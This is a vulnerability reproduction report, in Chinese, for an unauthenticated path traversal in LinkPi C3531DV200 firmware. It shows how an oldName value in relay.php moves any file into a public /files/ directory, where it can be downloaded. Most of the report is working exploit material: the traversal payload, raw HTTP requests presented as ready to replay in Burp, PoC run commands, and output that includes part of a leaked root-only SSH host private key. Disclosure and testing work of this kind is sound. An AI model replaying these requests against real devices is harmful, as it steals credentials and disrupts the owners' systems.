# VULN-relay-renamestorage-oldname-traversal —— LinkPi C3531DV200 20260930 `/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露 root-only SSH 主机私钥 `/usr/local/etc/ssh_host_rsa_key`）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi C3531DV200（HiSilicon HI3531DV200，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`）
- 组件：`/link/webflex/link/relay.php` → `/link/webflex/link/ctx/root.php` `Link\Ctx\Root::renameStorageFile()`（第 293–312 行）
- 根因：
  - `renameStorageFile()` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`），对 `newName` 检查 `/`、`\`、`..`，却把 `oldName` 原样拼进路径：`$oldPath = $dir . '/' . $oldName;`（`root.php` 第 303 行），未做任何校验。
  - `oldName` 里的 `../../` 逃出 `/root/usb`，`rename()` 以 root（php-fpm `-R`）把任意文件搬进 `/root/usb/`；nginx `location /files/ { alias /root/usb/; autoindex on; autoindex_format json; }`（`web.conf` / `default.conf` 第 117 行）把该目录未认证挂到 80 端口，于是「移动」即「读取」。
- 触发：未认证 `POST /link/relay.php`，JSON body `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key","newName":"<probe>.key"}}`：主机私钥被移到 `/root/usb/<probe>.key`，随后 `GET /files/<probe>.key` 直接读回。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` → 302 `/login.php`；触发前 `GET /files/<probe>.key` → 404；`dir="../.."` → `{"status":"error","msg":"参数错误"}`（`dir` 的守卫有效）；不存在的 `oldName` → `文件不存在`。
  - 触发：`oldName="../../usr/local/etc/ssh_host_rsa_key"` → `{"status":"success","msg":"重命名成功"}`。
  - 读回：`GET /files/<probe>.key` → 200，`-----BEGIN RSA PRIVATE KEY-----`（1.6 KB，固件里 0600 root-only 的 SSH 主机私钥）；`GET /files/`（autoindex JSON）列出该文件；触发后 `GET /dashboard.php` 仍 302。
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256 `bb7a2d50510f61c8da05c6e21c828a271747f1664621fadd964b0a1dbdc380af`）、`poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N；CWE-22/23）

## 2. 前置条件与边界

- 需要的配置：无（`service.json` php/nginx 默认开启；`/root/usb` 目录由 `init/filesystem.sh` / 镜像 `entry.sh` 建，nginx `/files/` alias 默认存在）。触发条件：访问 Web 端口 80；`relay.php` 在 web root 下，nginx `location ~\.php$` 可达。不依赖会话、不依赖 Digest、不依赖 U 盘插入。
- 影响边界：**读**（把目标文件搬进 `/root/usb` 后经 `/files/<name>` 下载）与**移**（被搬走的文件离开原位置，`I:L`）；`newName` 禁止 `/` 与 `..`，本方法无法还原、也不能直接写 webroot，因此不是 RCE 链。与 `VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName` 穿越把目录移进 webroot 得 RCE）是同文件不同方法、不同方向的两个缺陷。
- C3531DV200 特有：固件无 `/root/.ssh/id_rsa`、无 `/etc/shadow`；SSH 主机密钥在 `/usr/local/etc/ssh_host_{rsa,ecdsa,ed25519,dsa}_key`（0600 root-only），本条以 `ssh_host_rsa_key`（1.6 KB，`BEGIN RSA PRIVATE KEY`）为读回证据（ENC9 的 `/root/.ssh/id_rsa` 在本固件不存在，同一原语换目标文件）。
- 源码同源：`link/webflex/link/ctx/root.php` sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`，与 ENC1 / ENC2 / ENC9 20260930 逐字节一致；`renameStorageFile()` 第 293–312 行一致。上一轮 ENC1/ENC2 报告把 `renameStorageFile` 归到「都走 `resolveUsbPath()`，会拒绝 `..`」一栏（实际只覆盖 `dir`，漏了 `oldName`），本条更正。
- 本轮实测只在一次性实验室容器内进行（每次 `docker run` 新容器；被搬走的 `ssh_host_rsa_key` 随容器销毁），未在真机上复现。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-c3531dv200-20260930.zip`（125,638,743 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-c3531dv200-20260930.zip`，
  Last-Modified 2026-10-10 07:39:28 GMT）
  - zip sha256：`4f09bc678dfe2854eb88203683e063e550e9bdc9e30960c81f6abbce5c44c012`
  - zip 内：`rootfs.ext4`（337,222,208 字节，**Android sparse v1.0**，sha256 `e8987ed98700f16595201f18bc292dce6240d8cc743bd96bfea588f940718d47`）、
    `kernel`、`u-boot.bin`、`config`、`logo.bin/jpg`、`lcd.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=hi3531dv200`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `b4430f8cabf3956bd38a56f6f740affb39d7300266c91ce49778346442ce0455`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 4944 个文件。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 / ENC1V2 20260930 逐字节一致；
    `/usr/nginx/conf`（24 个文件）逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`。
  - 与 ENC1 20260930 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）与 2 个 `.swp` 外一致；`/link/bin` 少 `Monitor`、多 `Scriptor` 与 `gdb`；
    BusyBox 为 **v1.30.1**（ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，AHD01 为 1.34.1）；
    PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-c3531dv200:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（aarch64，glibc 2.29，`/lib/ld-linux-aarch64.so.1`，`/lib64/libc-2.29.so`）；
    动态链接的厂商二进制（busybox、`/link/bin/*`）在本 linux/arm64 容器原生运行；静态的厂商 php-fpm 与 nginx
    在本机 Apple-silicon VM CPU 上原生执行会 SIGILL，改用 `qemu-aarch64-static` 运行（`/usr/nginx/sbin/nginx`
    是包装脚本，把调用转给 `nginx.bin` + qemu，以覆盖 php-fpm 触发的 `nginx -s reload`）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.30.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：aarch64（aarch64-himix200-linux-gcc），glibc 2.29；ENC1 为 ARM32 uClibc。
  2. 机型配置：`group.json` `type`=C3531DV200；`hardware.json` `fac`/`model`=C3531DV200、`chip`=HI3531DV200、
     `function.remote`=false、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio25_1`、
     `mux`=`himm 0x010FF0048 0x1000`、`index`=201（ENC1 为 `himm` 型）；`config.json` 64.9K（多路 SDI/HDMI 输入）。
  3. `/link/bin/Monitor` 不存在（`app.sh` 的 `mk_mon_monitor()` 排除 chip=HI3531DV200）→ `/RPC6` 无后端；
     JSON-RPC 空指针条目改用 `/RPC2`→`/link/bin/NetManager`（同一 `JsonRPCServer` 实现）。
  4. BusyBox v1.30.1（ENC1 为 1.20.2）→ `tar` 拒绝符号链接成员，影响 `uploadPatch.php` 的 tar 解包。
  5. 本轮 21 条 VULN 迁移结果见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_c3531dv200_20260930 linkpi-c3531dv200:20260930
PORT=$(docker port linkpi_c3531dv200_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /files/rn_b5e0e01b.key` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 45 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 71 | `GET /files/rn_b5e0e01b.key` | 200 | 1679 |
| 83 | `GET /files/` | 200 |  |
| 95 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=153aa511dd35a68b5c1535f184728af7; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/rn_<hex>.key` → 404

```http
GET /files/rn_b5e0e01b.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：`POST /link/relay.php` → `root/renameStorageFile`，`dir="../.."` → 参数错误（`resolveUsbPath` 拒绝 `dir` 里的 `..`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_b5e0e01b.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=af8a2df243c0ce63a3479194e4fe3f4c; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：同方法，不存在的 `oldName` → 文件不存在

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_deab53b4", "newName": "rn_b5e0e01b.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=138eb564847751fefcb470dce46cd967; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：`POST /link/relay.php` → `root/renameStorageFile`，`oldName="../../usr/local/etc/ssh_host_rsa_key"`（`oldName` 无校验）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 135
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "../../usr/local/etc/ssh_host_rsa_key", "newName": "rn_b5e0e01b.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=cf7d6708f722ce0c4e450245f0a17ec8; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /files/rn_<hex>.key` → 200，`-----BEGIN RSA PRIVATE KEY-----`（root-only 主机私钥）

```http
GET /files/rn_b5e0e01b.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAnm7/c99o4B3jN5nzPCVn8+A11+d2zKurCeUIqLRgiqZPxVcJ
JGjwWtbQg69nHG3oZwHGQwqGiboN7EZLkqYEI6VZX9rin62pTHn7O1Zg/QGZqcKN
tN6FlRDFjbOvN2cLG5MIYCjZZwwUCLeHZyOEDZ6A3+OSXscl9TEiJmg+atlB72/S
Z5AGOro7hRpm4N61UYn19vmyaDg7d6IPDjt+lLZ5O5v9zznbJVybeaW5ZnkkZ5ND
R5VG3jf0oplBiOBsFRj1yVjuYyKZ…
```

### 第 7 步：读回：`GET /files/`（autoindex JSON）已列出 `rn_<hex>.key`

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_b5e0e01b.key", "type":"file", "mtime":"Sun, 23 Jun 2019 02:19:35 GMT", "size":1679 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层未受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-498c648f6db3e9e374aa5800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=601c0438ff6172785b232754f9cd4d21; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256 `bb7a2d50510f61c8da05c6e21c828a271747f1664621fadd964b0a1dbdc380af`
- nonce：`RV-498c648f6db3e9e374aa5800`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57600`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /files/rn_b5e0e01b.key -> 404 before trigger: HTTP 404` |
| PASS | `control: relay root/renameStorageFile with '..' in dir is rejected: HTTP 200 status='error' msg='参数错误'` |
| PASS | `control: relay root/renameStorageFile with a non-existent oldName is rejected: HTTP 200 status='error' msg='文件不存在'` |
| PASS | `trigger: relay root/renameStorageFile oldName='../../usr/local/etc/ssh_host_rsa_key' -> moved into /root/usb: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /files/rn_b5e0e01b.key -> 200, device SSH host private key (root-only 0600 in rootfs): HTTP 200 body[:60]='-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'` |
| PASS | `readback: GET /files/ (autoindex) now lists rn_b5e0e01b.key: HTTP 200 probe_in_listing=True` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机 USB 挂载点行为（容器里 `/root/usb` 为本地目录）。
- 把 `/usr/local/etc/ssh_host_*_key` 其它密钥、`/var/spool/cron/crontabs/root` 等一并搬出（同一原语，不重复取证）。
- 用本方法把文件还原回原位置（`newName` 禁止 `/` 与 `..`）；未评估在真机上搬走主机密钥对 SSH 登录的实际影响。
- 移动目录的情形（`rename()` 对目录同样生效，如把 `/link/webflex` 整目录搬走属破坏性测试，未做）。
- 来源地址（`REMOTE_ADDR`）取证：该接口不返回客户端地址；pcap 显示请求经 Docker 发布端口进入容器（宿主侧 127.0.0.1:<port>）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC9 同源交付（新挖掘出处、同一根因、以 `/root/.ssh/id_rsa` 取证）：`/Users/xuan/SEC/chat/linkpi_enc9_20260930/REPORT-VULN-relay-renamestorage-oldname-traversal.md`
- 同入口的其它 `Link\Ctx\Root` 缺陷（本交付内）：`VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName` 穿越 → RCE）、`VULN-relay-ctx-cmdinj-multi`（`delRecordFile` / `changeFacType` 等命令注入）。
- 固件原始文件：`link/webflex/link/ctx/root.php`（sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`）、`link/webflex/link/relay.php`、`usr/nginx/conf/web.conf`。
